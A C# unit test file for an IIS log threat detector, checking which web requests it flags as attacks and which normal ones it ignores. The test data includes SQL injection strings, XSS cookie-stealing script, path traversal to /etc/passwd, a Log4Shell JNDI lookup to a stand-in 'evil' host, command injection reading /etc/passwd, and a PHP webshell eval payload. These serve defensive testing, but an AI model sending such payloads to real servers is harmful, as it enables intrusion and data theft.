using IisLogs.Geo;
using IisLogs.Logs;

namespace IisLogs.Tests;

[Collection("Threat")]
public class ThreatDetectorTests
{
    private static LogEntry E(string stem, string query = "", string method = "GET", string ua = "Mozilla/5.0 (Windows NT 10.0; Win64; x64) Chrome/120")
        => new() { UriStem = stem, UriQuery = query, Method = method, UserAgent = ua };

    [Theory]
    [InlineData("/product", "id=1 UNION SELECT username,password FROM users", ThreatDetector.SqlI)]
    [InlineData("/product", "id=1%27%20or%20%271%27=%271", ThreatDetector.SqlI)]   // 编码 ' or '1'='1
    [InlineData("/item", "id=1 or 1=1", ThreatDetector.SqlI)]                       // 无引号同语式
    [InlineData("/search", "q=1;drop table users--", ThreatDetector.SqlI)]
    [InlineData("/x", "id=information_schema.tables", ThreatDetector.SqlI)]
    [InlineData("/c", "q=<script>alert(document.cookie)</script>", ThreatDetector.Xss)]
    [InlineData("/c", "q=%3Csvg%20onload=alert(1)%3E", ThreatDetector.Xss)]         // 编码 <svg onload
    [InlineData("/../../etc/passwd", "", ThreatDetector.Traversal)]
    [InlineData("/%2e%2e%2f%2e%2e%2fwindows/win.ini", "", ThreatDetector.Traversal)]
    [InlineData("/cmd", "c=${jndi:ldap://evil/x}", ThreatDetector.CmdI)]            // Log4Shell
    [InlineData("/ping", "h=127.0.0.1;cat /etc/passwd", ThreatDetector.CmdI)]
    [InlineData("/upload/shell.php", "", ThreatDetector.Webshell)]
    [InlineData("/a", "run=eval(base64_decode($_POST[1]))", ThreatDetector.Webshell)]
    [InlineData("/phpmyadmin/index.php", "", ThreatDetector.Scanner)]
    [InlineData("/.env", "", ThreatDetector.Webshell)]
    [InlineData("/x", "v=Shared Sub New : HttpContext.Current.Response.Write(1)", ThreatDetector.Webshell)] // 蚁剑内存马归 webshell
    public void Detects_Attacks(string stem, string query, string expectedCategory)
    {
        var t = ThreatDetector.Detect(E(stem, query));
        Assert.True(t.IsThreat, $"应识别为非法请求：{stem}?{query}");
        Assert.Equal(expectedCategory, t.Category);
    }

    [Fact]
    public void Detects_AttackUserAgent()
    {
        var t = ThreatDetector.Detect(E("/index", "", "GET", "sqlmap/1.7.2#stable"));
        Assert.True(t.IsThreat);
        Assert.Equal(ThreatDetector.BadUa, t.Category);
    }

    [Theory]
    [InlineData("TRACE")]
    [InlineData("CONNECT")]
    [InlineData("PROPFIND")]
    public void Detects_BadMethod(string method)
    {
        var t = ThreatDetector.Detect(E("/api", "", method));
        Assert.True(t.IsThreat);
        Assert.Equal(ThreatDetector.BadMethod, t.Category);
    }

    [Theory]
    [InlineData("/", "")]
    [InlineData("/index.html", "")]
    [InlineData("/api/products", "category=books&page=2&sort=created")]
    [InlineData("/search", "q=how to select rows and join tables")]     // 自然语言含 select/join，非注入
    [InlineData("/login", "user=zhang&pwd=abc123")]
    [InlineData("/order/list", "status=pending&from=2026-01-01")]
    [InlineData("/contact.php", "")]
    [InlineData("/admin/dashboard", "")]                                  // 正常后台访问不应被当扫描
    [InlineData("/blog/hello-world-and-1-equals-1", "")]
    [InlineData("/static/app.js", "v=1.2.3")]
    [InlineData("/product", "id=123")]
    [InlineData("/category/electronics", "brand=acme")]
    public void Ignores_Normal_Requests(string stem, string query)
    {
        var t = ThreatDetector.Detect(E(stem, query));
        Assert.False(t.IsThreat, $"普通请求被误判：{stem}?{query} -> {t.Category}");
    }

    [Fact]
    public void Standard_Rest_Verbs_Are_Not_Threats()
    {
        foreach (var m in new[] { "GET", "POST", "PUT", "DELETE", "OPTIONS", "PATCH", "HEAD" })
            Assert.False(ThreatDetector.Detect(E("/api/res/1", "", m)).IsThreat, $"{m} 不应判为非法方法");
    }

    [Fact]
    public void Severity_Maps_High_And_Medium()
    {
        Assert.Equal("high", ThreatDetector.Detect(E("/p", "id=1 union select 1,2")).Severity);
        Assert.Equal("medium", ThreatDetector.Detect(E("/phpmyadmin", "")).Severity);
    }

    [Fact]
    public void StaticEditorAsset_Is_Not_Flagged()
    {
        // 站点自身文章的配图（死链 404），不应判为扫描探测
        var t = ThreatDetector.Detect(E("/ueditor/net/upload/image/20150730/6357386838015505833204967.png"));
        Assert.False(t.IsThreat, $"编辑器目录下的静态图片被误判：{t.Category}");
    }

    [Theory]
    [InlineData("/ueditor/net/controller.ashx", "action=config")]      // 真正的 UEditor 探测（非静态后缀）
    [InlineData("/kindeditor/asp/upload_json.asp", "")]
    public void Editor_Probe_Endpoints_Still_Flagged(string stem, string query)
    {
        var t = ThreatDetector.Detect(E(stem, query));
        Assert.True(t.IsThreat, "编辑器控制器/探测请求应仍被识别");
    }

    [Fact]
    public void Static_Url_With_Payload_Still_Flagged()
    {
        // 即便以 .png 结尾，穿越/注入仍要抓
        Assert.True(ThreatDetector.Detect(E("/img/logo.png", "id=1+union+select+1,2")).IsThreat);
        Assert.True(ThreatDetector.Detect(E("/a/b/../../etc/passwd.png")).IsThreat);
    }

    [Theory]
    [InlineData("/a/./b", "")]                 // 单点相对路径 ./
    [InlineData("/static/./js/app.js", "")]
    [InlineData("/x", "p=%252e%2520%252e")]     // 仅 %25xx 双编码、未真出现 ../ 或 %2e%2e
    [InlineData("/tools/whois", "")]           // 站点自有 whois 工具页
    [InlineData("/search", "q=cats+or+dogs")]  // 裸词 OR，不是注入
    [InlineData("/filter", "a=1+and+b=2")]     // 正常 and 条件
    [InlineData("/help", "search=%22Transactions+in+GIS%22+OR+imputation+OR+%22gap+filling%22")] // 学术站布尔检索
    [InlineData("/search", "value=%60%60%60%60%60%60")]      // 一串反引号，无命令
    [InlineData("/search", "value=C:%5CWindows%5CSystem32%5Cdrivers%5Cfoo.inf")] // 搜 Windows 路径
    public void Not_Flagged_Per_Tightened_Rules(string stem, string query)
    {
        var t = ThreatDetector.Detect(E(stem, query));
        Assert.False(t.IsThreat, $"按收紧口径不应命中：{stem}?{query} -> {t.Category}");
    }

    [Theory]
    [InlineData("/read?f=....//....//etc/passwd", "")]   // 真出现 ../
    [InlineData("/read?f=..%2f..%2fwin.ini", "")]
    [InlineData("/a", "p=%2e%2e%2f%2e%2e")]              // %2e%2e 上级目录
    public void Real_Traversal_Still_Flagged(string stem, string query)
    {
        var t = ThreatDetector.Detect(E(stem, query));
        Assert.True(t.IsThreat && t.Category == ThreatDetector.Traversal, $"真穿越应命中：{stem}?{query}");
    }

    [Fact]
    public void Filter_IsThreat_And_Category_Works()
    {
        var attack = E("/p", "id=1 union select 1,2");
        var normal = E("/index.html");

        var onlyThreat = IisLogs.Query.FilterCompiler.Compile(
            new IisLogs.Query.FilterGroup
            {
                Logic = "and",
                Conditions = { new IisLogs.Query.FilterCondition { Field = "is_threat", Op = "eq", Value = "true" } }
            }, null, false, null, null);
        Assert.True(onlyThreat.Matches(attack));
        Assert.False(onlyThreat.Matches(normal));

        var byCat = IisLogs.Query.FilterCompiler.Compile(
            new IisLogs.Query.FilterGroup
            {
                Logic = "and",
                Conditions = { new IisLogs.Query.FilterCondition { Field = "threat_category", Op = "in", Values = new List<string> { "sqli", "xss" } } }
            }, null, false, null, null);
        Assert.True(byCat.Matches(attack));
        Assert.False(byCat.Matches(normal));
    }
}
